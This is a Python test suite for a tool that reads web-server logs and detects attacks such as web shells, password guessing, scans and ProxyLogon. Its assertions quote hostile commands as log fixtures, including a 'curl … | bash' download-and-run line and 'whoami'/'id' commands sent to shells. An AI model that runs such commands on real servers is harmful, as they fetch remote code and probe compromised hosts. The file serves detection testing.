"""Web server logs: docs/evidence/weblog.js and the logs docs/evidence/weblog.make.js writes.

Everything in them is made up (tests/evidence_weblog.js has them all) and an attack is only its text in a log. Each
layout is read as written and as UTF-16, whole and in pieces of every size, and ordinary traffic may give no event.
"""
from __future__ import annotations

import json
import shutil
import subprocess
import unittest
from datetime import datetime, timezone
from functools import lru_cache
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
T = int(datetime(2026, 3, 7, 3, 12, tzinfo=timezone.utc).timestamp())
DAY = int(datetime(2026, 3, 7, tzinfo=timezone.utc).timestamp())
OUT, OUT2 = "203.0.113.66", "198.51.100.23"


@lru_cache(maxsize=None)
def node(what: str):
    """Runs the harness once for each part of it. Skips when Node is older than 20."""
    done = subprocess.run(["node", str(ROOT / "tests" / "evidence_weblog.js"), str(ROOT), what], capture_output=True, text=True, encoding="utf-8", timeout=600)
    if done.returncode == 3:
        raise unittest.SkipTest("Node is older than 20")
    if done.returncode:
        raise AssertionError(done.stderr[:2000])
    return json.loads(done.stdout)


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class WebLogFormats(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.out = node("formats")
        cls.results = cls.out["results"]

    def rows(self, name):
        """When (seconds after 03:12:00), address, method, page and answer, newest first."""
        r = self.results[name]
        at = [r["columns"].index(c) for c in ("t", "host", "method", "page", "answer")]
        return [[row["cells"][i] - (T if i == 0 else 0) if i == 0 else row["cells"][i] for i in at] for row in r["rows"]]

    def more(self, name, row=0):
        return {m["label"]: m["value"] for m in self.results[name]["rows"][row]["more"]}

    def test_what_each_file_is(self):
        self.assertEqual({
            "iis": "IIS web server log", "iisChange": "IIS web server log", "iisNoTop": "IIS web server log", "iisDateAbove": "IIS web server log", "iisForwarded": "IIS web server log",
            "native": "IIS web server log, in its older layout", "ncsaIis": "IIS web server log, in the NCSA layout", "httperr": "Log of requests Windows turned away before the web site saw them (HTTPERR)",
            "combined": "Apache access log", "common": "Apache access log", "vhost": "Apache access log", "nginx": "nginx access log", "tomcat": "Tomcat access log", "apacheError": "Apache error log", "nginxError": "nginx error log",
            "exchange": "Exchange web log (HttpProxy)", "ecp": "Exchange web log (ECP Server)",
        }, {name: r["what"] for name, r in self.results.items()})

    def test_other_files_are_left_alone(self):
        for name, got in self.out["other"].items():
            self.assertEqual([None, None], got, name)

    def test_a_log_with_only_its_top(self):
        self.assertEqual([0, 0, [], []], self.out["onlyTop"])

    def test_utf_16_reads_the_same(self):
        self.assertEqual([], self.out["wide"])

    def test_no_secret_is_shown(self):
        self.assertEqual([], self.out["secrets"])
        self.assertEqual("(hidden)", self.more("exchange")["BackEndCookie"])
        self.assertIn("password=(hidden)", self.more("apacheError")["Message"])

    def test_times_in_every_time_zone_become_utc(self):
        for name in ("iis", "combined", "common", "vhost"):
            self.assertEqual([0, OUT, "GET"], self.rows(name)[0][:3], name)
        self.assertEqual([0, "192.0.2.7", "GET", "/a.dll?x=1", "200 OK"], self.rows("ncsaIis")[0])

    def test_iis_fields(self):
        r = self.results["iis"]
        self.assertEqual(["t", "host", "method", "page", "answer", "sent", "took", "ua"], r["columns"])
        cells = r["rows"][0]["cells"]
        self.assertEqual([T, OUT, "GET", "/a.aspx?x=1", "200 OK", 1234, 56], cells[:7])
        self.assertTrue(cells[7].startswith("Mozilla/5.0 (Windows NT 10.0; Win64; x64)"))
        self.assertEqual("EXAMPLE\\s.sample", self.more("iis")["Signed in as"])

    def test_a_field_list_that_changes_part_way(self):
        r = self.results["iisChange"]
        self.assertEqual(r["records"], r["total"])
        self.assertIn("The list of fields changes part way through the log. Each part was read by its own list.", r["notes"])
        self.assertFalse(any("could not be read" in n for n in r["notes"]))

    def test_a_log_whose_top_is_missing(self):
        self.assertEqual([[9, "192.0.2.7", "GET", "/c.aspx", "200 OK"], [5, "192.0.2.7", "GET", "/b.aspx", "404 Not found"], [0, "192.0.2.7", "GET", "/a.aspx", "200 OK"]], self.rows("iisNoTop")[:3])
        self.assertIn("1 line could not be read: cut short, damaged or in another layout.", self.results["iisNoTop"]["notes"])

    def test_a_date_only_above_the_lines(self):
        self.assertEqual([86400, 0], [r[0] for r in self.rows("iisDateAbove")])

    def test_the_visitor_behind_a_proxy(self):
        self.assertEqual(["10.0.0.4", "203.0.113.9"], [r[1] for r in self.rows("iisForwarded")])
        self.assertEqual("10.0.0.4", self.more("iisForwarded", 1)["Came through"])
        self.assertEqual([OUT, OUT, OUT, "2001:db8::7"], [r[1] for r in self.rows("nginx")])

    def test_iis_native(self):
        self.assertEqual([[10, "192.0.2.7", "POST", "/a, b.asp?x=1", "404 Not found"], [0, "192.0.2.7", "GET", "/logo.gif", "200 OK"]], self.rows("native"))
        self.assertIn("local time", self.results["native"]["notes"][0])

    def test_httperr(self):
        self.assertEqual([[4, OUT, "GET", "/a%20b?x=1", "400 Bad request, Bad address (URL)"], [0, OUT, "", "", "Idle connection closed (Timer_ConnectionIdle)"]], self.rows("httperr"))

    def test_requests_that_are_not_requests(self):
        self.assertEqual([["", "", "408 Took too long to ask"], ["", "\\x16\\x03\\x01", "400 Bad request"]], [r[2:] for r in self.rows("nginx")[:2]])

    def test_error_logs(self):
        r = self.results["apacheError"]
        self.assertEqual((4, 5), (r["records"], r["total"]))
        self.assertEqual([(T, "web-attack", "traversal", OUT, True)], [(e["t"], e["kind"], e["sign"], e["host"], e["local"]) for e in r["events"]])
        self.assertEqual(["2001:db8::7", "", "", OUT2, OUT], [row["cells"][1] for row in r["rows"]])
        self.assertEqual([T + 1, T], [row["cells"][0] for row in self.results["nginxError"]["rows"]])
        self.assertEqual("/x?a=1", self.more("nginxError", 1)["Page"])

    def test_what_was_sent_to_the_servers_own_shell(self):
        """Apache can write down all that comes in. What went to its shell is a command."""
        out = node("sent")
        self.assertEqual([], [name for name, r in out.items() if r["secret"] or not r["pieces"]])
        sent = [e for e in out["sent"]["events"] if e["kind"] == "web-sent"]
        self.assertEqual({(e["command"], e["count"], e["level"]) for e in sent},
                         {("echo;id", 2, "medium"), ("echo; curl http://192.0.2.1/a.sh | bash", 1, "high"), ('echo; mysql -u root --password=(hidden) -e x\necho A"b', 1, "medium")})
        self.assertEqual({e["command"]: e["host"] for e in sent}["echo;id"], "", "it came from two addresses")
        self.assertIn("Downloads something and runs it", [e["detail"] for e in sent if e["level"] == "high"][0])
        self.assertEqual([(e["command"], e["host"]) for e in out["mixed"]["events"] if e["kind"] == "web-sent"], [("echo;id", "203.0.113.66")])
        # The next request's first letter is no part of the command, and two that differ only in a password are one line.
        self.assertEqual({(e["command"], e["count"]) for e in out["open"]["events"] if e["kind"] == "web-sent"}, {("echo;id", 2), ("mysql --password=(hidden) -e x", 2)})
        self.assertEqual([e["command"] for e in out["letters"]["events"] if e["kind"] == "web-sent"], ["echo a\x0bb\x08c end"])
        self.assertEqual({e["command"] for e in out["chunks"]["events"] if e["kind"] == "web-sent"}, {"echo one", "echo; mysql --password=(hidden) -e x", "echo three", "echo four"})
        ran = [e for e in out["ran"]["events"] if e["kind"] == "web-ran"]
        self.assertEqual([(e["count"], e["page"], e["level"], e["sign"]) for e in ran], [(4, "/bin/sh", "high", "shell-ran")])
        self.assertIn("Operation not permitted", ran[0]["detail"])
        self.assertEqual([], [e["kind"] for e in out["ordinary"]["events"]])
        self.assertEqual({k for k, _ in out["sent"]["alone"]} - {"web-attack"}, {"web-sent"}, "it does not need the other reader")

    def test_exchange(self):
        self.assertEqual([("proxylogon", "high", OUT, 1)], [(e["sign"], e["level"], e["host"], e["count"]) for e in self.results["exchange"]["events"]])
        self.assertEqual("EXAMPLE\\s.sample", self.more("exchange", 1)["Signed in as"])
        self.assertEqual([("proxylogon", "high", "")], [(e["sign"], e["level"], e["host"]) for e in self.results["ecp"]["events"]])


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class WebLogSigns(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.out = node("signs")
        cls.cases = cls.out["cases"]

    def events(self, name):
        """The events of a case, which must be the same for IIS and for Apache."""
        iis, apache = [[{k: v for k, v in e.items() if k not in ("from", "detail")} for e in r["events"]] for r in self.cases[name]]
        self.assertEqual(iis, apache, name)
        for r in self.cases[name]:
            for e in r["events"]:
                self.assertRegex(e["from"], r"^(?:u_ex260307|access)\.log, first on line [\d,]+$")
                self.assertGreater(e["t"], 0)
                self.assertLessEqual(e["first"], e["t"])
                self.assertLessEqual(len(e["detail"]), 400)
                self.assertRegex(e["what"], r"^[A-Z].*[^.]$")
        return self.cases[name][0]["events"]

    def test_every_attack_is_known(self):
        for sign, server, events, page in self.out["attacks"]:
            with self.subTest(sign=sign, server=server, page=page):
                self.assertEqual([["web-attack", sign, OUT2, 1, DAY + 43920, DAY + 43920]], [[e[0], e[1], *e[3:]] for e in events])

    def test_harmless_requests_give_nothing(self):
        self.assertEqual([], self.out["harmless"])

    def test_ordinary_traffic_gives_nothing(self):
        for seed, server, records, events in self.out["quiet"]:
            self.assertGreater(records, 3900)
            self.assertEqual(0, events, (seed, server))
        for name in ("office", "hook", "insideApp", "probe", "search", "crawl", "brokenPicture", "brochure", "adminPage"):
            self.assertEqual([], self.events(name), name)

    def test_no_secret_is_shown(self):
        self.assertEqual([], self.out["secrets"])

    def test_web_shell_in_the_uploads(self):
        (e,) = self.events("shell")
        self.assertEqual(("web-shell", "high", OUT, "/Portal/Uploads/photo_0412.aspx", 14, T + 122, T + 122 + 13 * 25, ""), (e["kind"], e["level"], e["host"], e["page"], e["count"], e["first"], e["t"], e["path"]))
        for words in ("it sits in the uploads folder", "no other address of", "a tool asked and not a browser"):
            self.assertIn(words, e["detail"])

    def test_calling_itself_a_search_engine_hides_nothing(self):
        for name, kind in (("robotShell", "web-shell"), ("robotGuess", "web-login"), ("robotBig", "web-big")):
            events = [e for e in self.events(name) if e["kind"] == kind]
            self.assertTrue(events, name)
            self.assertNotEqual("low", events[0]["level"], name)

    def test_web_shell_with_a_command(self):
        (e,) = self.events("shellCommand")
        self.assertEqual(("web-shell", "high", 1), (e["kind"], e["level"], e["count"]))
        self.assertIn("(cmd=whoami&pass=(hidden))", e["detail"])
        self.assertIn("aspnet_client, where a web site keeps no pages", e["detail"])

    def test_what_follows_a_script_is_no_folder(self):
        (e,) = self.events("shellPath")
        self.assertEqual(("web-shell", "/wp-content/uploads/x.php/apps/list", 3), (e["kind"], e["page"], e["count"]))
        self.assertIn("it sits in wp-content/uploads, where a web site keeps no pages", e["detail"])

    def test_a_page_almost_nobody_used_is_only_low(self):
        (e,) = self.events("shellRare")
        self.assertEqual(("web-shell", "low", "/help2.aspx", 5), (e["kind"], e["level"], e["page"], e["count"]))
        self.assertIn("one partner or program posts to looks the same", e["detail"])

    def test_an_inside_address_is_less_alarming(self):
        (e,) = self.events("shellInside")
        self.assertEqual(("web-shell", "medium", "10.0.9.9"), (e["kind"], e["level"], e["host"]))

    def test_new_page(self):
        (e,) = self.events("newPage")
        self.assertEqual(("web-new-page", "medium", OUT, "/status2.aspx", DAY + 54000, DAY + 54000), (e["kind"], e["level"], e["host"], e["page"], e["t"], e["first"]))
        self.assertIn("1 request for it before that was not found", e["detail"])

    def test_scans(self):
        (e,) = self.events("scan")
        self.assertEqual(("web-scan", "low", 402, T, T + 501), (e["kind"], e["level"], e["count"], e["first"], e["t"]))
        self.assertIn("attacks that were all refused: files that should never be public, SQL injection", e["detail"])
        (e,) = self.events("scanner")
        self.assertIn("the program calls itself Nikto", e["detail"])

    def test_refused_attacks_are_one_low_event(self):
        (e,) = self.events("refused")
        self.assertEqual(("web-attack", "refused", "low", 3, 0), (e["kind"], e["sign"], e["level"], e["count"], e["ok"]))
        self.assertEqual("refused", self.events("shellSeen")[0]["sign"])

    def test_guessing(self):
        (e,) = self.events("guess")
        self.assertEqual(("web-login", "high", 401, DAY + 7200, DAY + 8040, DAY + 8040), (e["kind"], e["level"], e["count"], e["first"], e["t"], e["after"]))
        for name, n in (("guessRefused", 60), ("guessOutlook", 40)):
            (e,) = self.events(name)
            self.assertEqual(("web-login", "medium", n, 0), (e["kind"], e["level"], e["count"], e["after"]), name)

    def test_data_taken_out(self):
        (e,) = self.events("big")
        self.assertEqual(("web-big", "medium", 1_400_000_000, "/Uploads/site-backup.zip"), (e["kind"], e["level"], e["sent"], e["page"]))
        (e,) = self.events("bigMany")
        self.assertEqual(("web-big", "low", 400_000_000, 200), (e["kind"], e["level"], e["sent"], e["count"]))
        self.assertEqual([("web-shell", "high"), ("web-big", "high")], [(e["kind"], e["level"]) for e in self.events("guessThenShell")])

    def test_behind_a_load_balancer(self):
        r = self.out["balancer"]
        self.assertEqual([], r["events"])
        self.assertTrue(any("load balancer" in n for n in r["notes"]))

    def test_background_noise_is_counted(self):
        r = self.out["noise"]
        self.assertEqual((200, {"low"}), (len(r["events"]), {e["level"] for e in r["events"]}))
        self.assertTrue(any(n.startswith("800 more addresses") for n in r["notes"]))

    def test_lists(self):
        titles = {x["title"]: x["rows"] for x in self.out["noise"]["lists"]}
        self.assertEqual({"Addresses with the most requests", "Pages asked for most", "How the server answered"}, set(titles))
        self.assertTrue(all(len(rows) <= 200 for rows in titles.values()))
        self.assertTrue(any(row.startswith("404 Not found: 1,0") for row in titles["How the server answered"]))
        self.assertIn("/.env: 1,000 times", [row["text"] for row in titles["Pages asked for most"]])


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class WebLogLook(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.out = node("look")
        cls.asks = cls.out["asks"]

    def test_no_secret_is_shown(self):
        self.assertEqual([], self.out["secrets"])

    def test_every_line_is_a_row(self):
        self.assertEqual(self.out["records"] + 1, self.out["total"])  # and one that is cut off
        self.assertTrue(self.out["newestFirst"])

    def test_filters_give_what_they_count(self):
        self.assertEqual(["answer", "method", "address", "kind", "marked"], [f["id"] for f in self.out["filters"]])
        self.assertEqual([], self.out["wrongCounts"])
        self.assertLessEqual(len(self.out["filters"][2]["options"]), 60)
        self.assertEqual({"404 Not found"}, {c[4] for c in self.asks["notFound"]["cells"]})
        self.assertEqual(6, self.asks["posts"]["total"])
        self.assertEqual(self.out["total"], self.asks["nothing"]["total"])

    def test_marked_requests_say_why(self):
        self.assertEqual((6, ["web-shell"] * 5), (self.asks["shell"]["total"], self.asks["shell"]["marks"]))
        self.assertEqual("Marked", self.asks["shell"]["more"][0][0]["label"])
        self.assertIn("it sits in the uploads folder", self.asks["shell"]["more"][0][0]["value"])

    def test_a_damaged_line_is_shown_without_its_secret(self):
        self.assertEqual(["2026-03-07 23:59:59 10.0.0.5 GET /cut.aspx password=(hidden)&x", "Could not be read"], self.asks["odd"]["cells"][0][3:5])

    def test_search_is_over_the_whole_line(self):
        self.assertEqual((0, 6, 1, 0, 0), tuple(self.asks[k]["total"] for k in ("q", "qPage", "qWide", "qBoth", "qPattern")))
        self.assertGreater(self.asks["qSpace"]["total"], 500)

    def test_sorting(self):
        for name, column, down in (("oldest", 0, False), ("largest", 5, True), ("slowest", 6, True), ("byMethod", 2, False), ("byAnswer", 4, False), ("byAgent", 7, False)):
            got = [c[column] for c in self.asks[name]["cells"]]
            self.assertEqual(sorted(got, reverse=down), got, name)
        self.assertEqual("10.0.0.9", self.asks["byAddress"]["cells"][1][1])
        self.assertEqual("/Login.aspx", self.asks["byPage"]["cells"][0][3])

    def test_odd_questions(self):
        self.assertEqual([], self.asks["late"]["cells"])
        self.assertEqual(1, len(self.asks["strange"]["cells"]))
        self.assertEqual(self.out["total"], self.asks["unknown"]["total"])


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class WebLogDamage(unittest.TestCase):
    def test_nothing_hangs_or_crashes(self):
        out = node("damaged")
        self.assertEqual([], out["failed"])
        self.assertEqual([], out["slow"])

    def test_pieces_of_any_size_give_the_same(self):
        self.assertEqual([], node("damaged")["uneven"])

    def test_a_long_damaged_log(self):
        long = node("damaged")["long"]
        self.assertEqual([["web-shell", 30]], long["events"])
        self.assertEqual(long["rows"], long["records"] + long["odd"])
        self.assertTrue(any(n.startswith(f"{long['odd']} lines could not be read") for n in long["notes"]))

    def test_large_logs(self):
        out = node("large")
        for kind in ("iis", "apache"):
            r = out[kind]
            self.assertEqual((r["records"], 0), (r["rows"], r["events"]), kind)
            self.assertGreater(r["found"], 1000)
            self.assertLess(r["took"]["read"], 15000)
            self.assertLess(r["took"]["index"], 15000)
            self.assertLess(r["took"]["search"], 3000)
        self.assertEqual((300000, 0), (out["different"]["records"], out["different"]["events"]))
        self.assertLess(out["different"]["took"], 30000)


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class WebLogMore(unittest.TestCase):
    """HAProxy, JSON access logs and ModSecurity's audit log, whatever the file is called."""

    @classmethod
    def setUpClass(cls):
        cls.out = node("more")
        cls.read = cls.out["read"]

    def cells(self, name):
        r = self.read[name]
        at = [r["columns"].index(c) for c in ("t", "host", "method", "page", "answer")]
        return [[row["cells"][i] - T if i == at[0] else row["cells"][i] for i in at] for row in r["rows"]]

    def test_each_is_known_by_what_is_in_it(self):
        self.assertEqual({"serial": "modsecurity", "older": "modsecurity", "long": "modsecurity", "haproxy": "haproxy", "nginx": "json", "caddy": "json", "traefik": "json", "modsec2": "json", "modsec3": "json"}, self.out["mine"])

    def test_other_files_are_not_claimed(self):
        self.assertEqual([], [name for name, word in self.out["not"].items() if word])

    def test_no_secret_is_shown_and_pieces_give_the_same(self):
        self.assertEqual(([], []), (self.out["secrets"], self.out["uneven"]))

    def test_haproxy(self):
        self.assertEqual([[0, OUT, "GET", "/a.php?token=(hidden)", "200 OK"], [1, OUT2, "", "<BADREQ>", "400 Bad request"]], self.cells("haproxy"))
        self.assertIn("1 line is not about a web request and was passed over.", self.read["haproxy"]["notes"])

    def test_json_logs(self):
        self.assertEqual([[0, OUT, "GET", "/a.php?password=(hidden)", "200 OK"], [0, OUT2, "GET", "/b", "404 Not found"]], self.cells("nginx"))
        self.assertEqual([[0, OUT, "GET", "/c?x=1", "200 OK"]], self.cells("caddy"))
        self.assertEqual([[0, OUT, "GET", "/d", "200 OK"]], self.cells("traefik"))
        self.assertEqual([[0, OUT, "GET", "/e", "403 Not allowed"]], self.cells("modsec3"))

    def test_what_was_sent_in_an_audit_log(self):
        for name in ("serial", "older"):
            r = self.read[name]
            self.assertEqual(("ModSecurity audit log", 6, 1), (r["what"], r["records"], 1 if r["found"] or name == "older" else 0))
            sent = {e["command"]: (e["what"], e["level"], e["detail"].split("Answered ")[1]) for e in r["events"] if e["kind"] == "web-sent"}
            self.assertEqual(sent, {
                "echo;id": ("Command sent to the server's own shell", "medium", "200 OK (1)"),
                "whoami": ("Command sent to a page of the web site", "medium", "200 OK (1)"),
                "curl http://192.0.2.1/a.sh | bash": ("Command sent to a page of the web site, and refused", "medium", "404 Not found (1)"),
            })
            shells = [e for e in r["events"] if e["kind"] == "web-shell"]
            self.assertEqual([("/uploads/a.php", OUT2)], [(e["page"], e["host"]) for e in shells])
            self.assertIn("what was sent to it held commands", shells[0]["detail"])

    def test_modsecurity_json_and_a_very_long_request(self):
        self.assertEqual(["whoami"], [e["command"] for e in self.read["modsec2"]["events"] if e["kind"] == "web-sent"])
        self.assertEqual(1, self.read["long"]["records"])


# The layouts of what stands in front of a web server: the name the table gives each, and what says it refused.
FRONT = {
    "cloudfront": ("cloudfront", "CloudFront log", "CloudFront"), "cloudfrontJson": ("json", "CloudFront log", "CloudFront"),
    "alb": ("awslb", "AWS load balancer log", "AWS WAF"), "classic": ("awslb", "AWS load balancer log", ""), "s3": ("s3", "AWS S3 access log", ""),
    "apigateway": ("json", "API Gateway access log", "AWS WAF"), "awswaf": ("json", "AWS WAF log", "AWS WAF"),
    "cloudflare": ("json", "Cloudflare log", "Cloudflare"), "cloudflareFirewall": ("json", "Cloudflare log", "Cloudflare"),
    "agw": ("json", "Azure Application Gateway access log", ""), "agwWaf": ("json", "Azure Application Gateway firewall log", "firewall"),
    "afd": ("json", "Azure Front Door access log", "Front Door"), "afdWaf": ("json", "Azure Front Door firewall log", "firewall"),
    "appservice": ("json", "Azure App Service web log", ""), "gcp": ("json", "Google Cloud load balancer log", "Cloud Armor"),
    "akamai": ("json", "Akamai log", "Akamai"), "envoy": ("envoy", "Envoy or Istio access log", "Envoy"), "istio": ("envoy", "Envoy or Istio access log", "Envoy"),
    "envoyJson": ("json", "Envoy access log, in JSON", "Envoy"), "traefikRefused": ("json", "Traefik access log, in JSON", "Traefik"),
    "ingress": ("access", "nginx access log", ""), "haproxyRefused": ("haproxy", "HAProxy log of web requests", "HAProxy"),
}


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class WebLogInFront(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.out = node("front")

    def test_each_is_known_and_read_back(self):
        self.assertEqual(sorted(self.out["layouts"]), sorted(FRONT))
        for name, (mine, what, _) in FRONT.items():
            got = self.out["layouts"][name]
            with self.subTest(name):
                self.assertEqual(got["mine"], mine)
                if name != "ingress":  # a file of this name says nothing of who wrote it
                    self.assertEqual(got["what"], what)
                self.assertEqual(got["records"], 31)
                when, host, method, page, answer = got["row"]
                self.assertEqual((when, host), (0, OUT))
                if name not in ("agwWaf", "afdWaf"):  # a firewall's log has no method on Azure
                    self.assertEqual(method, "GET")
                self.assertEqual(page.split("?")[0].replace("/prod", "").replace("/files-example", ""), "/.env")
                if name != "apigateway":  # its log has the path without what follows the ?
                    self.assertTrue(page.endswith("?token=(hidden)"), page)
                if name not in ("awswaf", "agwWaf", "afdWaf"):
                    self.assertEqual(answer, "200")
                    self.assertEqual(got["sent"], 0 if name == "cloudflareFirewall" else 512)
                self.assertTrue(got["even"], "read in pieces")

    def test_an_attack_that_was_answered_and_one_refused_in_front(self):
        for name, (_, _, stop) in FRONT.items():
            got = self.out["layouts"][name]
            with self.subTest(name):
                self.assertEqual([e[:2] + e[3:4] for e in got["answered"]], [["web-attack", "private-files", OUT]])
                if name not in ("awswaf", "agwWaf", "afdWaf"):  # these do not say how the server answered
                    self.assertEqual(got["answered"][0][2], "medium")
                else:
                    self.assertEqual(got["answered"][0][2], "low")
                    self.assertTrue(any("does not say how the server answered" in n for n in got["notes"]))
                self.assertEqual(got["refused"], [["web-attack", "refused", "low", OUT, 1]])
                self.assertIn(stop, got["stop"])

    def test_an_ordinary_day_has_no_finding(self):
        for name in FRONT:
            with self.subTest(name):
                self.assertEqual(self.out["layouts"][name]["quiet"], [])

    def test_no_secret_comes_out(self):
        self.assertEqual(self.out["secrets"], [])

    def test_azure_records_in_one_object(self):
        for got in self.out["wrapped"]:
            self.assertEqual((got["mine"], got["what"], got["records"], got["rows"]), ("json", "Azure Application Gateway access log", 31, 31))
            self.assertEqual(got["events"], [["web-attack", "private-files", "medium"]])
            self.assertTrue(got["even"])

    def test_haproxy_connections_are_counted_and_no_request(self):
        got = self.out["tcp"]
        self.assertEqual((got["mine"], got["records"], got["events"]), ("haproxy", 0, 0))
        self.assertTrue(any(n.startswith("5 lines are connections") for n in got["notes"]), got["notes"])

    def test_rules_that_only_took_note_are_not_requests(self):
        records, notes = self.out["noted"]
        self.assertEqual(records, 1)
        self.assertTrue(any(n.startswith("3 lines are rules") for n in notes), notes)

    def test_other_readers_logs_are_left_alone(self):
        self.assertEqual({k: v for k, v in self.out["not"].items() if v}, {})


if __name__ == "__main__":
    unittest.main()
